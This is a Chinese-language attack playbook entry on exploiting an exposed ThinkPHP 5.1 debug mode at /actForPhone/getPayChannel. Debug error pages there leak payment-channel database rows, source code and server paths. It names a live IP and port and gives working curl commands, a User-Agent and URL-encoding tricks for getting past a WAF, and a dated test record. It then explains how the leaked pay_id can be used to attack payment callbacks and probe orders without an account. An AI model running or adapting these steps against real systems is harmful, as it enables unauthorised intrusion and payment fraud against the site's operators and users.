# /actForPhone/getPayChannel —— ThinkPHP5.1 app_debug 500 调试页泄露 pay_config 真实渠道行与 Pay.php 源码窗口

## 1. 前置条件
- 目标：ThinkPHP 5.1.x（实测 5.1.39）应用，`app_debug=true`（生产调试模式未关）。
- 无需任何账号 / token / Cookie，纯 GET 即达。
- 目标端点：`/actForPhone/getPayChannel`（`application/api/controller/Pay.php` 的 `payChannel` 方法）。
- 适用面：所有使用同一份 proxy_api 代码的站群主机（同一 app 目录结构 `/www/wwwroot/<app>/proxy_api/...`）。

## 2. 原理
`Pay::payChannel()` 在进入自身鉴权/业务判断前，方法体已通过模型把 `pay_config` 表的渠道行取到内存
并逐条迭代（`Pay.php:56-74` 的 `getSelectPayWay(...)` 调用）。当后续读取
`$customerFind['superior_id']`（line 65）时，`$customerFind` 不含该键 → PHP 8 抛
`ErrorException: 未定义数组索引: superior_id` → ThinkPHP 异常处理器把它渲染成完整的 500 调试页。

调试页在 Call Stack 的参数区会把**当前实参原样打印**，于是 `getSelectPayWay(null, [...], 'pay_name')`
的第二个参数（即 `pay_config` 表的一行）被完整回吐；`pre` 区另附 `Pay.php:56-74` 源码窗口与绝对路径。
前端变量区还能看到 `payConfig=object(pay_config)`，坐实数据源表名。

> 注意：这是**配置信息泄露**，不是鉴权绕过。泄露物为渠道 id / 名称 / 渠道号与源码片段，不含密钥。

## 3. 复现命令
```bash
HOST=20.255.185.243; PORT=9009      # 替换为目标
UA="Artemis-Research-Contact"        # 需过 WAF 卡口时用

# ① 破题发：token 空 + action=test → 确认端点存活、方法体已持有 pay_config 模型对象
curl -sk --noproxy '*' -A "$UA" \
  "https://$HOST:$PORT/actForPhone/getPayChannel?token=&action=test" \
  -o p01.body -w '%{http_code} %{size_download}\n'
# 期望：500 / ~33164B

# ② 取渠道真值发：token 非空 + channel=web → 流程走到 getSelectPayWay 的渠道行迭代
curl -sk --noproxy '*' -A "$UA" \
  "https://$HOST:$PORT/actForPhone/getPayChannel?token=x&channel=web" \
  -o p02.body -w '%{http_code} %{size_download}\n'
# 期望：500 / ~32635B

# ③ 对照组（必做，排除全站 500 假阳性）
curl -sk --noproxy '*' -A "$UA" "https://$HOST:$PORT/actForPhone/myOrder"                 -w ' %{http_code} %{size_download}\n'
curl -sk --noproxy '*' -A "$UA" "https://$HOST:$PORT/actForPhone/ajaxbangdingForPhone"    -w ' %{http_code} %{size_download}\n'
# 期望：200 / 63B —— 证明 500 是该端点的异常形状驱动，而非统一拦截
```

## 4. 判据
三条同时成立才判定命中：

1. **HTTP 500 且体积 >30KB**（ThinkPHP 调试页量级），而不是 200/63B 的业务拒绝；
2. body（去标签后）含 `[8] ErrorException in /www/wwwroot/<app>/proxy_api/application/api/controller/Pay.php line 65`
   以及可读的 line 56-74 源码窗口与绝对路径；
3. Call Stack 参数区出现 `pay_config` 表行的**真实字段值**（`id` / `channel_name` / `channel`），
   而不是 null 或占位。

命中后的关键文本形状（实测原文）：
```
h1: 未定义数组索引: superior_id
h2: [8] ErrorException in /www/wwwroot/<app>/proxy_api/application/api/controller/Pay.php line 65
Call Stack:
  at getSelectPayWay(null, ['id' => 154, 'channel_name' => '中金支付', 'channel' => 9462, ...], 'pay_name') in Pay.php line 86
  at Pay->payChannel(object(Request))
  at ReflectionMethod->invokeArgs(object(Pay), [object(Request)]) in Container.php line 395
  at Container->invokeReflectMethod(object(Pay), object(ReflectionMethod), ['token' => 'x', 'channel' => 'web', 'convert' => false]) in Module.php line 131
```
（`id` 数值、`channel_name`、`channel` 随库内数据变化，此处仅示形状。）

源码窗口（line 56-74 关键行）：
```
56 }
57   if ($v['pay_name'] == '支付宝支付') $arr[] = $v['channel'];
58 }
59 if (!empty($arr)) {
60   $key = mt_rand(0, count($arr) - 1);
...
65   $superior_id = (int)$customerFind['superior_id']??0;
66   $is_proxy = (int)$customerFind['is_proxy'];
69   $cusFind = Db::table('business_customer')->where('id',$superior_id)->field($fields)->find();
```

## 5. 泄露收益（对资金下发链路的价值）
1. **`pay_config` 真实行**：`id` / `channel_name` / `channel` 三字段真值。`id`（支付渠道主键）可直接作为
   支付回调端点的 `pay_id` 参数首选值——把「盲猜 pay_id」变成「有真值可打」，显著降低充值/回调面成本。
2. **渠道存在性 oracle 衔接**：用该 `pay_id` 打 `/pay/<通道方法>`（如 `xsYlPay`），观察响应体积分叉
   （如 68B 与其他长度的稳定差）即可判渠道/订单是否存在，无需账号。
3. **源码窗口**：参数校验顺序、字段名、`superior_id` / `is_proxy` 语义，可反推 `business_customer`
   上下级代理与分润模型。
4. **绝对路径**：确认 `<app>/proxy_api/application/api/controller/` 部署结构，便于定位同目录其他控制器
   （Pay.php / Bank.php / Customer.php …）的调试页读点。

## 6. 失败时的常见原因
| 现象 | 原因 | 处置 |
|---|---|---|
| 200 + `请求非法,没有用户信息!`（63B） | token 空值分支先 return，或该版本方法体已加空值保护 | 改 `token=x&channel=web`；仍 200 则该读点已修复，换端点 |
| 200 + 业务 JSON，无调试页 | 参数未进危险读点 | 换 `channel=web`、`action=test` 等让它走深的分支 |
| 统一友好错误页 / 空 500 | `app_debug` 已关 | 此路不通，直接放弃该路线 |
| 只有一行 Fatal，无源码窗口 | 自定义异常模板或 `error_reporting` 被压掉 | 降级为「行号 oracle」，仅用行号/报错文本推断 |
| WAF 拦参数 | `[]`、引号被过滤 | URL 编码 `%5B%5D`，或改用等价标量参数组合 |
| 全站任意路径都 500 | 不是本端点特征 | 必须做对照组（`myOrder` / `ajaxbangdingForPhone` 应 200/63B） |

## 7. 实测记录（2026-11-08，替换 HOST/PORT 后应可重跑）
- 目标：20.255.185.243:9009（Host 默认 vhost），本机 `curl -sk --noproxy '*'` 直连（未走采集代理，故无 traffic_refs）。
- ① `GET /actForPhone/getPayChannel?token=&action=test` → **HTTP 500 / 33164B**，
  `未定义数组索引: superior_id`、`Pay.php line 65`、变量区 `payConfig=object(pay_config)`（落盘 p01.body）。
- ② `GET /actForPhone/getPayChannel?token=x&channel=web` → **HTTP 500 / 32635B**，
  Call Stack 出现 `getSelectPayWay(null, ['id'=>154,'channel_name'=>'中金支付','channel'=>9462,...], 'pay_name') in Pay.php line 86`
  + `Pay->payChannel(object(Request))`，并附 `Pay.php:56-74` 源码窗口（落盘 p02.body）。
- 对照：`/actForPhone/myOrder` → 200/63B，`/actForPhone/ajaxbangdingForPhone` → 200/63B。
- 结论：调试页由 ThinkPHP 异常处理器渲染，`pay_config` 行字段为库内真值 → 判定成立。

## 8. 边界与关联
- 本条为调试页信息泄露（app_debug 开 + 未捕获的 array index 异常），**不是鉴权绕过**；
  泄露内容为渠道 id / 名称 / 渠道号与源码片段，**不含密钥或商户号私钥**。
- 同一 `app_debug` 机理的姊妹触发点见 **kb#526**（`Bank.php:701-731` / `tixianForPhone`，数组参数触发）。
  本条是**不同文件、不同方法**（`Pay.php:56-74` / `payChannel`），且数据面新增 `pay_config` 真实行，
  报告阶段可按机理归并，但保留本条渠道真值证据，勿混为一条。
- 证伪条件：若 `GET /actForPhone/getPayChannel?token=x&channel=web` 重投不再返回 500 调试页，
  或调试页 Call Stack 中不再出现 `pay_config` 行字段，则本结论失效。